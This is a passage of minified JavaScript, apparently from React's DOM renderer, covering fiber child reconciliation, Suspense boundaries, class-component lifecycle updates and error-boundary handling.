				if (S.$$typeof === Dl) return g(d, o, m, Qu(o, S), O);
				en(o, S);
			}
			return null;
		}
		function Y(d, o, m, S) {
			for (
				var O = null, Z = null, D = o, q = (o = 0), jl = null;
				D !== null && q < m.length;
				q++
			) {
				D.index > q ? ((jl = D), (D = null)) : (jl = D.sibling);
				var $ = y(d, D, m[q], S);
				if ($ === null) {
					D === null && (D = jl);
					break;
				}
				l && D && $.alternate === null && t(d, D),
					(o = n($, o, q)),
					Z === null ? (O = $) : (Z.sibling = $),
					(Z = $),
					(D = jl);
			}
			if (q === m.length) return e(d, D), I && Te(d, q), O;
			if (D === null) {
				for (; q < m.length; q++)
					(D = p(d, m[q], S)),
						D !== null &&
							((o = n(D, o, q)),
							Z === null ? (O = D) : (Z.sibling = D),
							(Z = D));
				return I && Te(d, q), O;
			}
			for (D = a(D); q < m.length; q++)
				(jl = g(D, d, q, m[q], S)),
					jl !== null &&
						(l &&
							jl.alternate !== null &&
							D.delete(jl.key === null ? q : jl.key),
						(o = n(jl, o, q)),
						Z === null ? (O = jl) : (Z.sibling = jl),
						(Z = jl));
			return (
				l &&
					D.forEach(function (oe) {
						return t(d, oe);
					}),
				I && Te(d, q),
				O
			);
		}
		function H(d, o, m, S) {
			if (m == null) throw Error(h(151));
			for (
				var O = null,
					Z = null,
					D = o,
					q = (o = 0),
					jl = null,
					$ = m.next();
				D !== null && !$.done;
				q++, $ = m.next()
			) {
				D.index > q ? ((jl = D), (D = null)) : (jl = D.sibling);
				var oe = y(d, D, $.value, S);
				if (oe === null) {
					D === null && (D = jl);
					break;
				}
				l && D && oe.alternate === null && t(d, D),
					(o = n(oe, o, q)),
					Z === null ? (O = oe) : (Z.sibling = oe),
					(Z = oe),
					(D = jl);
			}
			if ($.done) return e(d, D), I && Te(d, q), O;
			if (D === null) {
				for (; !$.done; q++, $ = m.next())
					($ = p(d, $.value, S)),
						$ !== null &&
							((o = n($, o, q)),
							Z === null ? (O = $) : (Z.sibling = $),
							(Z = $));
				return I && Te(d, q), O;
			}
			for (D = a(D); !$.done; q++, $ = m.next())
				($ = g(D, d, q, $.value, S)),
					$ !== null &&
						(l &&
							$.alternate !== null &&
							D.delete($.key === null ? q : $.key),
						(o = n($, o, q)),
						Z === null ? (O = $) : (Z.sibling = $),
						(Z = $));
			return (
				l &&
					D.forEach(function (Oh) {
						return t(d, Oh);
					}),
				I && Te(d, q),
				O
			);
		}
		function nl(d, o, m, S) {
			if (
				(typeof m == "object" &&
					m !== null &&
					m.type === Al &&
					m.key === null &&
					(m = m.props.children),
				typeof m == "object" && m !== null)
			) {
				switch (m.$$typeof) {
					case P:
						l: {
							for (var O = m.key; o !== null; ) {
								if (o.key === O) {
									if (((O = m.type), O === Al)) {
										if (o.tag === 7) {
											e(d, o.sibling),
												(S = u(o, m.props.children)),
												(S.return = d),
												(d = S);
											break l;
										}
									} else if (
										o.elementType === O ||
										(typeof O == "object" &&
											O !== null &&
											O.$$typeof === Kl &&
											cr(O) === o.type)
									) {
										e(d, o.sibling),
											(S = u(o, m.props)),
											Wa(S, m),
											(S.return = d),
											(d = S);
										break l;
									}
									e(d, o);
									break;
								} else t(d, o);
								o = o.sibling;
							}
							m.type === Al
								? ((S = Se(m.props.children, d.mode, S, m.key)),
								  (S.return = d),
								  (d = S))
								: ((S = Yu(
										m.type,
										m.key,
										m.props,
										null,
										d.mode,
										S
								  )),
								  Wa(S, m),
								  (S.return = d),
								  (d = S));
						}
						return c(d);
					case zl:
						l: {
							for (O = m.key; o !== null; ) {
								if (o.key === O)
									if (
										o.tag === 4 &&
										o.stateNode.containerInfo ===
											m.containerInfo &&
										o.stateNode.implementation ===
											m.implementation
									) {
										e(d, o.sibling),
											(S = u(o, m.children || [])),
											(S.return = d),
											(d = S);
										break l;
									} else {
										e(d, o);
										break;
									}
								else t(d, o);
								o = o.sibling;
							}
							(S = xc(m, d.mode, S)), (S.return = d), (d = S);
						}
						return c(d);
					case Kl:
						return (
							(O = m._init), (m = O(m._payload)), nl(d, o, m, S)
						);
				}
				if (Ul(m)) return Y(d, o, m, S);
				if (Rl(m)) {
					if (((O = Rl(m)), typeof O != "function"))
						throw Error(h(150));
					return (m = O.call(m)), H(d, o, m, S);
				}
				if (typeof m.then == "function") return nl(d, o, tn(m), S);
				if (m.$$typeof === Dl) return nl(d, o, Qu(d, m), S);
				en(d, m);
			}
			return (typeof m == "string" && m !== "") ||
				typeof m == "number" ||
				typeof m == "bigint"
				? ((m = "" + m),
				  o !== null && o.tag === 6
						? (e(d, o.sibling),
						  (S = u(o, m)),
						  (S.return = d),
						  (d = S))
						: (e(d, o),
						  (S = gc(m, d.mode, S)),
						  (S.return = d),
						  (d = S)),
				  c(d))
				: e(d, o);
		}
		return function (d, o, m, S) {
			try {
				ka = 0;
				var O = nl(d, o, m, S);
				return (ua = null), O;
			} catch (D) {
				if (D === wa || D === Zu) throw D;
				var Z = Fl(29, D, null, d.mode);
				return (Z.lanes = S), (Z.return = d), Z;
			} finally {
			}
		};
	}
	var na = ir(!0),
		fr = ir(!1),
		rt = E(null),
		St = null;
	function $t(l) {
		var t = l.alternate;
		z(Sl, Sl.current & 1),
			z(rt, l),
			St === null &&
				(t === null ||
					la.current !== null ||
					t.memoizedState !== null) &&
				(St = l);
	}
	function sr(l) {
		if (l.tag === 22) {
			if ((z(Sl, Sl.current), z(rt, l), St === null)) {
				var t = l.alternate;
				t !== null && t.memoizedState !== null && (St = l);
			}
		} else Ft();
	}
	function Ft() {
		z(Sl, Sl.current), z(rt, rt.current);
	}
	function Ht(l) {
		M(rt), St === l && (St = null), M(Sl);
	}
	var Sl = E(0);
	function an(l) {
		for (var t = l; t !== null; ) {
			if (t.tag === 13) {
				var e = t.memoizedState;
				if (
					e !== null &&
					((e = e.dehydrated), e === null || e.data === "$?" || Gi(e))
				)
					return t;
			} else if (t.tag === 19 && t.memoizedProps.revealOrder !== void 0) {
				if ((t.flags & 128) !== 0) return t;
			} else if (t.child !== null) {
				(t.child.return = t), (t = t.child);
				continue;
			}
			if (t === l) break;
			for (; t.sibling === null; ) {
				if (t.return === null || t.return === l) return null;
				t = t.return;
			}
			(t.sibling.return = t.return), (t = t.sibling);
		}
		return null;
	}
	function Fc(l, t, e, a) {
		(t = l.memoizedState),
			(e = e(a, t)),
			(e = e == null ? t : R({}, t, e)),
			(l.memoizedState = e),
			l.lanes === 0 && (l.updateQueue.baseState = e);
	}
	var Ic = {
		enqueueSetState: function (l, t, e) {
			l = l._reactInternals;
			var a = tt(),
				u = Jt(a);
			(u.payload = t),
				e != null && (u.callback = e),
				(t = kt(l, u, a)),
				t !== null && (et(t, l, a), Xa(t, l, a));
		},
		enqueueReplaceState: function (l, t, e) {
			l = l._reactInternals;
			var a = tt(),
				u = Jt(a);
			(u.tag = 1),
				(u.payload = t),
				e != null && (u.callback = e),
				(t = kt(l, u, a)),
				t !== null && (et(t, l, a), Xa(t, l, a));
		},
		enqueueForceUpdate: function (l, t) {
			l = l._reactInternals;
			var e = tt(),
				a = Jt(e);
			(a.tag = 2),
				t != null && (a.callback = t),
				(t = kt(l, a, e)),
				t !== null && (et(t, l, e), Xa(t, l, e));
		},
	};
	function rr(l, t, e, a, u, n, c) {
		return (
			(l = l.stateNode),
			typeof l.shouldComponentUpdate == "function"
				? l.shouldComponentUpdate(a, n, c)
				: t.prototype && t.prototype.isPureReactComponent
				? !Da(e, a) || !Da(u, n)
				: !0
		);
	}
	function or(l, t, e, a) {
		(l = t.state),
			typeof t.componentWillReceiveProps == "function" &&
				t.componentWillReceiveProps(e, a),
			typeof t.UNSAFE_componentWillReceiveProps == "function" &&
				t.UNSAFE_componentWillReceiveProps(e, a),
			t.state !== l && Ic.enqueueReplaceState(t, t.state, null);
	}
	function Oe(l, t) {
		var e = t;
		if ("ref" in t) {
			e = {};
			for (var a in t) a !== "ref" && (e[a] = t[a]);
		}
		if ((l = l.defaultProps)) {
			e === t && (e = R({}, e));
			for (var u in l) e[u] === void 0 && (e[u] = l[u]);
		}
		return e;
	}
	var un =
		typeof reportError == "function"
			? reportError
			: function (l) {
					if (
						typeof window == "object" &&
						typeof window.ErrorEvent == "function"
					) {
						var t = new window.ErrorEvent("error", {
							bubbles: !0,
							cancelable: !0,
							message:
								typeof l == "object" &&
								l !== null &&
								typeof l.message == "string"
									? String(l.message)
									: String(l),
							error: l,
						});
						if (!window.dispatchEvent(t)) return;
					} else if (
						typeof process == "object" &&
						typeof process.emit == "function"
					) {
						process.emit("uncaughtException", l);
						return;
					}
					console.error(l);
			  };
	function dr(l) {
		un(l);
	}
	function hr(l) {
		console.error(l);
	}
	function mr(l) {
		un(l);
	}
	function nn(l, t) {
		try {
			var e = l.onUncaughtError;
			e(t.value, { componentStack: t.stack });
		} catch (a) {
			setTimeout(function () {
				throw a;
			});
		}
	}
	function vr(l, t, e) {
		try {
			var a = l.onCaughtError;
			a(e.value, {
				componentStack: e.stack,
				errorBoundary: t.tag === 1 ? t.stateNode : null,
			});
		} catch (u) {
			setTimeout(function () {
				throw u;
			});
		}
	}
	function Pc(l, t, e) {
		return (
			(e = Jt(e)),
			(e.tag = 3),
			(e.payload = { element: null }),
			(e.callback = function () {
				nn(l, t);
			}),
			e
		);
	}
	function yr(l) {
		return (l = Jt(l)), (l.tag = 3), l;
	}
	function gr(l, t, e, a) {
		var u = e.type.getDerivedStateFromError;
		if (typeof u == "function") {
			var n = a.value;
			(l.payload = function () {
				return u(n);
			}),
				(l.callback = function () {
					vr(t, e, a);
				});
		}
		var c = e.stateNode;
		c !== null &&
			typeof c.componentDidCatch == "function" &&
			(l.callback = function () {
				vr(t, e, a),
					typeof u != "function" &&
						(ae === null ? (ae = new Set([this])) : ae.add(this));
				var i = a.stack;
				this.componentDidCatch(a.value, {
					componentStack: i !== null ? i : "",
				});
			});
	}
	function O0(l, t, e, a, u) {
		if (
			((e.flags |= 32768),
			a !== null && typeof a == "object" && typeof a.then == "function")
		) {
			if (
				((t = e.alternate),
				t !== null && qa(t, e, u, !0),
				(e = rt.current),
				e !== null)
			) {
				switch (e.tag) {
					case 13:
						return (
							St === null
								? Ei()
								: e.alternate === null && hl === 0 && (hl = 3),
							(e.flags &= -257),
							(e.flags |= 65536),
							(e.lanes = u),
							a === Mc
								? (e.flags |= 16384)
								: ((t = e.updateQueue),
								  t === null
										? (e.updateQueue = new Set([a]))
										: t.add(a),
								  ji(l, a, u)),
							!1
						);
					case 22:
						return (
							(e.flags |= 65536),
							a === Mc
								? (e.flags |= 16384)
								: ((t = e.updateQueue),
								  t === null
										? ((t = {
												transitions: null,
												markerInstances: null,
												retryQueue: new Set([a]),
										  }),
										  (e.updateQueue = t))
										: ((e = t.retryQueue),
										  e === null
												? (t.retryQueue = new Set([a]))
												: e.add(a)),
								  ji(l, a, u)),
							!1
						);
				}
				throw Error(h(435, e.tag));
			}
			return ji(l, a, u), Ei(), !1;
		}
		if (I)
			return (
				(t = rt.current),
				t !== null
					? ((t.flags & 65536) === 0 && (t.flags |= 256),
					  (t.flags |= 65536),
					  (t.lanes = u),
					  a !== pc &&
							((l = Error(h(422), { cause: a })), Ca(ct(l, e))))
					: (a !== pc &&
							((t = Error(h(423), { cause: a })), Ca(ct(t, e))),
					  (l = l.current.alternate),
					  (l.flags |= 65536),
					  (u &= -u),
					  (l.lanes |= u),
					  (a = ct(a, e)),
					  (u = Pc(l.stateNode, a, u)),
					  Dc(l, u),
					  hl !== 4 && (hl = 2)),
				!1
			);
		var n = Error(h(520), { cause: a });
		if (
			((n = ct(n, e)),
			eu === null ? (eu = [n]) : eu.push(n),
			hl !== 4 && (hl = 2),
			t === null)
		)
			return !0;
		(a = ct(a, e)), (e = t);
		do {
			switch (e.tag) {
				case 3:
					return (
						(e.flags |= 65536),
						(l = u & -u),
						(e.lanes |= l),
						(l = Pc(e.stateNode, a, l)),
						Dc(e, l),
						!1
					);
				case 1:
					if (
						((t = e.type),
						(n = e.stateNode),
						(e.flags & 128) === 0 &&
							(typeof t.getDerivedStateFromError == "function" ||
								(n !== null &&
									typeof n.componentDidCatch == "function" &&
									(ae === null || !ae.has(n)))))
					)
						return (
							(e.flags |= 65536),
							(u &= -u),
							(e.lanes |= u),
							(u = yr(u)),
							gr(u, l, e, a),
							Dc(e, u),
							!1
						);
			}
			e = e.return;
		} while (e !== null);
		return !1;
	}
	var xr = Error(h(461)),
		El = !1;
	function Ml(l, t, e, a) {
		t.child = l === null ? fr(t, null, e, a) : na(t, l.child, e, a);
	}
	function br(l, t, e, a, u) {
		e = e.render;
		var n = t.ref;
		if ("ref" in a) {
			var c = {};
			for (var i in a) i !== "ref" && (c[i] = a[i]);
		} else c = a;
		return (
			ze(t),
			(a = qc(l, t, e, c, n, u)),
			(i = Bc()),
			l !== null && !El
				? (Yc(l, t, u), Ct(l, t, u))
				: (I && i && bc(t), (t.flags |= 1), Ml(l, t, a, u), t.child)
		);
	}
	function Sr(l, t, e, a, u) {
		if (l === null) {
			var n = e.type;
			return typeof n == "function" &&
				!yc(n) &&
				n.defaultProps === void 0 &&
				e.compare === null
				? ((t.tag = 15), (t.type = n), pr(l, t, n, a, u))
				: ((l = Yu(e.type, null, a, t, t.mode, u)),
				  (l.ref = t.ref),
				  (l.return = t),
				  (t.child = l));
		}
		if (((n = l.child), !ii(l, u))) {
			var c = n.memoizedProps;
			if (
				((e = e.compare),
				(e = e !== null ? e : Da),
				e(c, a) && l.ref === t.ref)
			)
				return Ct(l, t, u);
		}
		return (
			(t.flags |= 1),
			(l = Mt(n, a)),
			(l.ref = t.ref),
			(l.return = t),
			(t.child = l)
		);
	}
	function pr(l, t, e, a, u) {
		if (l !== null) {
			var n = l.memoizedProps;
			if (Da(n, a) && l.ref === t.ref)
				if (((El = !1), (t.pendingProps = a = n), ii(l, u)))
					(l.flags & 131072) !== 0 && (El = !0);
				else return (t.lanes = l.lanes), Ct(l, t, u);
		}
		return li(l, t, e, a, u);
	}
	function Tr(l, t, e) {
		var a = t.pendingProps,
			u = a.children,
			n = l !== null ? l.memoizedState : null;
		if (a.mode === "hidden") {
			if ((t.flags & 128) !== 0) {
				if (((a = n !== null ? n.baseLanes | e : e), l !== null)) {
					for (u = t.child = l.child, n = 0; u !== null; )
						(n = n | u.lanes | u.childLanes), (u = u.sibling);
					t.childLanes = n & ~a;
				} else (t.childLanes = 0), (t.child = null);
				return Er(l, t, a, e);
			}
			if ((e & 536870912) !== 0)
				(t.memoizedState = { baseLanes: 0, cachePool: null }),
					l !== null && Lu(t, n !== null ? n.cachePool : null),
					n !== null ? ps(t, n) : Uc(),
					sr(t);
			else
				return (
					(t.lanes = t.childLanes = 536870912),
					Er(l, t, n !== null ? n.baseLanes | e : e, e)
				);
		} else
			n !== null
				? (Lu(t, n.cachePool), ps(t, n), Ft(), (t.memoizedState = null))
				: (l !== null && Lu(t, null), Uc(), Ft());
		return Ml(l, t, u, e), t.child;
	}
	function Er(l, t, e, a) {
		var u = Ac();
		return (
			(u = u === null ? null : { parent: bl._currentValue, pool: u }),
			(t.memoizedState = { baseLanes: e, cachePool: u }),
			l !== null && Lu(t, null),
			Uc(),
			sr(t),
			l !== null && qa(l, t, a, !0),
			null
		);
	}
	function cn(l, t) {
		var e = t.ref;
		if (e === null) l !== null && l.ref !== null && (t.flags |= 4194816);
		else {
			if (typeof e != "function" && typeof e != "object")
				throw Error(h(284));
			(l === null || l.ref !== e) && (t.flags |= 4194816);
		}
	}
	function li(l, t, e, a, u) {
		return (
			ze(t),
			(e = qc(l, t, e, a, void 0, u)),
			(a = Bc()),
			l !== null && !El
				? (Yc(l, t, u), Ct(l, t, u))
				: (I && a && bc(t), (t.flags |= 1), Ml(l, t, e, u), t.child)
		);
	}
	function Nr(l, t, e, a, u, n) {
		return (
			ze(t),
			(t.updateQueue = null),
			(e = Es(t, a, e, u)),
			Ts(l),
			(a = Bc()),
			l !== null && !El
				? (Yc(l, t, n), Ct(l, t, n))
				: (I && a && bc(t), (t.flags |= 1), Ml(l, t, e, n), t.child)
		);
	}
	function jr(l, t, e, a, u) {
		if ((ze(t), t.stateNode === null)) {
			var n = We,
				c = e.contextType;
			typeof c == "object" && c !== null && (n = Cl(c)),
				(n = new e(a, n)),
				(t.memoizedState =
					n.state !== null && n.state !== void 0 ? n.state : null),
				(n.updater = Ic),
				(t.stateNode = n),
				(n._reactInternals = t),
				(n = t.stateNode),
				(n.props = a),
				(n.state = t.memoizedState),
				(n.refs = {}),
				Oc(t),
				(c = e.contextType),
				(n.context = typeof c == "object" && c !== null ? Cl(c) : We),
				(n.state = t.memoizedState),
				(c = e.getDerivedStateFromProps),
				typeof c == "function" &&
					(Fc(t, e, c, a), (n.state = t.memoizedState)),
				typeof e.getDerivedStateFromProps == "function" ||
					typeof n.getSnapshotBeforeUpdate == "function" ||
					(typeof n.UNSAFE_componentWillMount != "function" &&
						typeof n.componentWillMount != "function") ||
					((c = n.state),
					typeof n.componentWillMount == "function" &&
						n.componentWillMount(),
					typeof n.UNSAFE_componentWillMount == "function" &&
						n.UNSAFE_componentWillMount(),
					c !== n.state && Ic.enqueueReplaceState(n, n.state, null),
					La(t, a, n, u),
					Qa(),
					(n.state = t.memoizedState)),
				typeof n.componentDidMount == "function" &&
					(t.flags |= 4194308),
				(a = !0);
		} else if (l === null) {
			n = t.stateNode;
			var i = t.memoizedProps,
				f = Oe(e, i);
			n.props = f;
			var v = n.context,
				x = e.contextType;
			(c = We), typeof x == "object" && x !== null && (c = Cl(x));
			var p = e.getDerivedStateFromProps;
			(x =
				typeof p == "function" ||
				typeof n.getSnapshotBeforeUpdate == "function"),
				(i = t.pendingProps !== i),
				x ||
					(typeof n.UNSAFE_componentWillReceiveProps != "function" &&
						typeof n.componentWillReceiveProps != "function") ||
					((i || v !== c) && or(t, n, a, c)),
				(Kt = !1);
			var y = t.memoizedState;
			(n.state = y),
				La(t, a, n, u),
				Qa(),
				(v = t.memoizedState),
				i || y !== v || Kt
					? (typeof p == "function" &&
							(Fc(t, e, p, a), (v = t.memoizedState)),
					  (f = Kt || rr(t, e, f, a, y, v, c))
							? (x ||
									(typeof n.UNSAFE_componentWillMount !=
										"function" &&
										typeof n.componentWillMount !=
											"function") ||
									(typeof n.componentWillMount ==
										"function" && n.componentWillMount(),
									typeof n.UNSAFE_componentWillMount ==
										"function" &&
										n.UNSAFE_componentWillMount()),
							  typeof n.componentDidMount == "function" &&
									(t.flags |= 4194308))
							: (typeof n.componentDidMount == "function" &&
									(t.flags |= 4194308),
							  (t.memoizedProps = a),
							  (t.memoizedState = v)),
					  (n.props = a),
					  (n.state = v),
					  (n.context = c),
					  (a = f))
					: (typeof n.componentDidMount == "function" &&
							(t.flags |= 4194308),
					  (a = !1));
		} else {
			(n = t.stateNode),
				_c(l, t),
				(c = t.memoizedProps),
				(x = Oe(e, c)),
				(n.props = x),
				(p = t.pendingProps),
				(y = n.context),
				(v = e.contextType),
				(f = We),
				typeof v == "object" && v !== null && (f = Cl(v)),
				(i = e.getDerivedStateFromProps),
				(v =
					typeof i == "function" ||
					typeof n.getSnapshotBeforeUpdate == "function") ||
					(typeof n.UNSAFE_componentWillReceiveProps != "function" &&
						typeof n.componentWillReceiveProps != "function") ||
					((c !== p || y !== f) && or(t, n, a, f)),
				(Kt = !1),
				(y = t.memoizedState),
				(n.state = y),
				La(t, a, n, u),
				Qa();
			var g = t.memoizedState;
			c !== p ||
			y !== g ||
			Kt ||
			(l !== null && l.dependencies !== null && Xu(l.dependencies))
				? (typeof i == "function" &&
						(Fc(t, e, i, a), (g = t.memoizedState)),
				  (x =
						Kt ||
						rr(t, e, x, a, y, g, f) ||
						(l !== null &&
							l.dependencies !== null &&
							Xu(l.dependencies)))
						? (v ||
								(typeof n.UNSAFE_componentWillUpdate !=
									"function" &&
									typeof n.componentWillUpdate !=
										"function") ||
								(typeof n.componentWillUpdate == "function" &&
									n.componentWillUpdate(a, g, f),
								typeof n.UNSAFE_componentWillUpdate ==
									"function" &&
									n.UNSAFE_componentWillUpdate(a, g, f)),
						  typeof n.componentDidUpdate == "function" &&
								(t.flags |= 4),
						  typeof n.getSnapshotBeforeUpdate == "function" &&
								(t.flags |= 1024))
						: (typeof n.componentDidUpdate != "function" ||
								(c === l.memoizedProps &&
									y === l.memoizedState) ||
								(t.flags |= 4),
						  typeof n.getSnapshotBeforeUpdate != "function" ||
								(c === l.memoizedProps &&
									y === l.memoizedState) ||
								(t.flags |= 1024),
						  (t.memoizedProps = a),
						  (t.memoizedState = g)),
				  (n.props = a),
				  (n.state = g),
				  (n.context = f),
				  (a = x))
				: (typeof n.componentDidUpdate != "function" ||
						(c === l.memoizedProps && y === l.memoizedState) ||
						(t.flags |= 4),
				  typeof n.getSnapshotBeforeUpdate != "function" ||
						(c === l.memoizedProps && y === l.memoizedState) ||
						(t.flags |= 1024),
				  (a = !1));
		}
		return (
			(n = a),
			cn(l, t),
			(a = (t.flags & 128) !== 0),
			n || a
				? ((n = t.stateNode),
				  (e =
						a && typeof e.getDerivedStateFromError != "function"
							? null
							: n.render()),
				  (t.flags |= 1),
				  l !== null && a
						? ((t.child = na(t, l.child, null, u)),
						  (t.child = na(t, null, e, u)))
						: Ml(l, t, e, u),
				  (t.memoizedState = n.state),
				  (l = t.child))
				: (l = Ct(l, t, u)),
			l
		);
	}
	function zr(l, t, e, a) {
		return Ha(), (t.flags |= 256), Ml(l, t, e, a), t.child;
	}
	var ti = {
		dehydrated: null,
		treeContext: null,
		retryLane: 0,
		hydrationErrors: null,
	};
	function ei(l) {
		return { baseLanes: l, cachePool: hs() };
	}
	function ai(l, t, e) {
		return (l = l !== null ? l.childLanes & ~e : 0), t && (l |= ot), l;
	}
	function Ar(l, t, e) {
		var a = t.pendingProps,
			u = !1,
			n = (t.flags & 128) !== 0,
			c;
		if (
			((c = n) ||
				(c =
					l !== null && l.memoizedState === null
						? !1
						: (Sl.current & 2) !== 0),
			c && ((u = !0), (t.flags &= -129)),
			(c = (t.flags & 32) !== 0),
			(t.flags &= -33),
			l === null)
		) {
			if (I) {
				if ((u ? $t(t) : Ft(), I)) {
					var i = dl,
						f;
					if ((f = i)) {
						l: {
							for (f = i, i = bt; f.nodeType !== 8; ) {
								if (!i) {
									i = null;
									break l;
								}
								if (((f = yt(f.nextSibling)), f === null)) {
									i = null;
									break l;
								}
							}
							i = f;
						}
						i !== null
							? ((t.memoizedState = {
									dehydrated: i,
									treeContext:
										pe !== null
											? { id: Ot, overflow: _t }
											: null,
									retryLane: 536870912,
									hydrationErrors: null,
							  }),
							  (f = Fl(18, null, null, 0)),
							  (f.stateNode = i),
							  (f.return = t),
							  (t.child = f),
							  (Bl = t),
							  (dl = null),
							  (f = !0))
							: (f = !1);
					}
					f || Ne(t);
				}
				if (
					((i = t.memoizedState),
					i !== null && ((i = i.dehydrated), i !== null))
				)
					return Gi(i) ? (t.lanes = 32) : (t.lanes = 536870912), null;
				Ht(t);
			}
			return (
				(i = a.children),
				(a = a.fallback),
				u
					? (Ft(),
					  (u = t.mode),
					  (i = fn({ mode: "hidden", children: i }, u)),
					  (a = Se(a, u, e, null)),
					  (i.return = t),
					  (a.return = t),
					  (i.sibling = a),
					  (t.child = i),
					  (u = t.child),
					  (u.memoizedState = ei(e)),
					  (u.childLanes = ai(l, c, e)),
					  (t.memoizedState = ti),
					  a)
					: ($t(t), ui(t, i))
			);
		}
		if (
			((f = l.memoizedState),
			f !== null && ((i = f.dehydrated), i !== null))
		) {
			if (n)
				t.flags & 256
					? ($t(t), (t.flags &= -257), (t = ni(l, t, e)))
					: t.memoizedState !== null
					? (Ft(), (t.child = l.child), (t.flags |= 128), (t = null))
					: (Ft(),
					  (u = a.fallback),
					  (i = t.mode),
					  (a = fn({ mode: "visible", children: a.children }, i)),
					  (u = Se(u, i, e, null)),
					  (u.flags |= 2),
					  (a.return = t),
					  (u.return = t),
					  (a.sibling = u),
					  (t.child = a),
					  na(t, l.child, null, e),
					  (a = t.child),
					  (a.memoizedState = ei(e)),
					  (a.childLanes = ai(l, c, e)),
					  (t.memoizedState = ti),
					  (t = u));
			else if (($t(t), Gi(i))) {
				if (((c = i.nextSibling && i.nextSibling.dataset), c))
					var v = c.dgst;
				(c = v),
					(a = Error(h(419))),
					(a.stack = ""),
					(a.digest = c),
					Ca({ value: a, source: null, stack: null }),
					(t = ni(l, t, e));
			} else if (
				(El || qa(l, t, e, !1), (c = (e & l.childLanes) !== 0), El || c)
			) {
				if (
					((c = fl),
					c !== null &&
						((a = e & -e),
						(a = (a & 42) !== 0 ? 1 : Xn(a)),
						(a = (a & (c.suspendedLanes | e)) !== 0 ? 0 : a),
						a !== 0 && a !== f.retryLane))
				)
					throw ((f.retryLane = a), ke(l, a), et(c, l, a), xr);
				i.data === "$?" || Ei(), (t = ni(l, t, e));
			} else
				i.data === "$?"
					? ((t.flags |= 192), (t.child = l.child), (t = null))
					: ((l = f.treeContext),
					  (dl = yt(i.nextSibling)),
					  (Bl = t),
					  (I = !0),
					  (Ee = null),
					  (bt = !1),
					  l !== null &&
							((ft[st++] = Ot),
							(ft[st++] = _t),
							(ft[st++] = pe),
							(Ot = l.id),
							(_t = l.overflow),
							(pe = t)),
					  (t = ui(t, a.children)),
					  (t.flags |= 4096));
			return t;
		}
		return u
			? (Ft(),
			  (u = a.fallback),
			  (i = t.mode),
			  (f = l.child),
			  (v = f.sibling),
			  (a = Mt(f, { mode: "hidden", children: a.children })),
			  (a.subtreeFlags = f.subtreeFlags & 65011712),
			  v !== null
					? (u = Mt(v, u))
					: ((u = Se(u, i, e, null)), (u.flags |= 2)),
			  (u.return = t),
			  (a.return = t),
			  (a.sibling = u),
			  (t.child = a),
			  (a = u),
			  (u = t.child),
			  (i = l.child.memoizedState),
			  i === null
					? (i = ei(e))
					: ((f = i.cachePool),
					  f !== null
							? ((v = bl._currentValue),
							  (f = f.parent !== v ? { parent: v, pool: v } : f))
							: (f = hs()),
					  (i = { baseLanes: i.baseLanes | e, cachePool: f })),
			  (u.memoizedState = i),
			  (u.childLanes = ai(l, c, e)),
			  (t.memoizedState = ti),
			  a)
			: ($t(t),
			  (e = l.child),
			  (l = e.sibling),
			  (e = Mt(e, { mode: "visible", children: a.children })),
			  (e.return = t),
			  (e.sibling = null),
			  l !== null &&
					((c = t.deletions),
					c === null
						? ((t.deletions = [l]), (t.flags |= 16))
						: c.push(l)),
			  (t.child = e),
			  (t.memoizedState = null),
			  e);
	}
	function ui(l, t) {
		return (
			(t = fn({ mode: "visible", children: t }, l.mode)),
			(t.return = l),
			(l.child = t)
		);
	}
	function fn(l, t) {
		return (
			(l = Fl(22, l, null, t)),
			(l.lanes = 0),
			(l.stateNode = {
				_visibility: 1,
				_pendingMarkers: null,
				_retryCache: null,
				_transitions: null,
			}),
			l
		);
	}
	function ni(l, t, e) {
		return (
			na(t, l.child, null, e),
			(l = ui(t, t.pendingProps.children)),
			(l.flags |= 2),
			(t.memoizedState = null),
			l
		);
	}
	function Mr(l, t, e) {
		l.lanes |= t;
		var a = l.alternate;
		a !== null && (a.lanes |= t), Ec(l.return, t, e);
	}
	function ci(l, t, e, a, u) {
		var n = l.memoizedState;
		n === null
			? (l.memoizedState = {
					isBackwards: t,
					rendering: null,
					renderingStartTime: 0,
					last: a,
					tail: e,
					tailMode: u,
			  })
			: ((n.isBackwards = t),
			  (n.rendering = null),
			  (n.renderingStartTime = 0),
			  (n.last = a),
			  (n.tail = e),
			  (n.tailMode = u));
	}
	function Or(l, t, e) {
		var a = t.pendingProps,
			u = a.revealOrder,
			n = a.tail;
		if ((Ml(l, t, a.children, e), (a = Sl.current), (a & 2) !== 0))
			(a = (a & 1) | 2), (t.flags |= 128);
		else {
			if (l !== null && (l.flags & 128) !== 0)
				l: for (l = t.child; l !== null; ) {
					if (l.tag === 13) l.memoizedState !== null && Mr(l, e, t);
					else if (l.tag === 19) Mr(l, e, t);
					else if (l.child !== null) {
						(l.child.return = l), (l = l.child);
						continue;
					}
					if (l === t) break l;
					for (; l.sibling === null; ) {
						if (l.return === null || l.return === t) break l;
						l = l.return;
					}
					(l.sibling.return = l.return), (l = l.sibling);
				}
			a &= 1;
		}
		switch ((z(Sl, a), u)) {
			case "forwards":
				for (e = t.child, u = null; e !== null; )
					(l = e.alternate),
						l !== null && an(l) === null && (u = e),
						(e = e.sibling);
				(e = u),
					e === null
						? ((u = t.child), (t.child = null))
						: ((u = e.sibling), (e.sibling = null)),
					ci(t, !1, u, e, n);
				break;
			case "backwards":
				for (e = null, u = t.child, t.child = null; u !== null; ) {
					if (((l = u.alternate), l !== null && an(l) === null)) {
						t.child = u;
						break;
					}
					(l = u.sibling), (u.sibling = e), (e = u), (u = l);
				}
				ci(t, !0, e, null, n);
				break;
			case "together":
				ci(t, !1, null, null, void 0);
				break;
			default:
				t.memoizedState = null;
		}
		return t.child;
	}
	function Ct(l, t, e) {
		if (
			(l !== null && (t.dependencies = l.dependencies),
			(ee |= t.lanes),
			(e & t.childLanes) === 0)
		)
			if (l !== null) {
				if ((qa(l, t, e, !1), (e & t.childLanes) === 0)) return null;
			} else return null;
		if (l !== null && t.child !== l.child) throw Error(h(153));
		if (t.child !== null) {
			for (
				l = t.child,
					e = Mt(l, l.pendingProps),
					t.child = e,
					e.return = t;
				l.sibling !== null;

			)
				(l = l.sibling),
					(e = e.sibling = Mt(l, l.pendingProps)),
					(e.return = t);
			e.sibling = null;
		}
		return t.child;
	}
	function ii(l, t) {
		return (l.lanes & t) !== 0
			? !0
			: ((l = l.dependencies), !!(l !== null && Xu(l)));
	}
	function _0(l, t, e) {
		switch (t.tag) {
			case 3:
				sl(t, t.stateNode.containerInfo),
					Vt(t, bl, l.memoizedState.cache),
					Ha();
				break;
			case 27:
			case 5:
				qn(t);
				break;
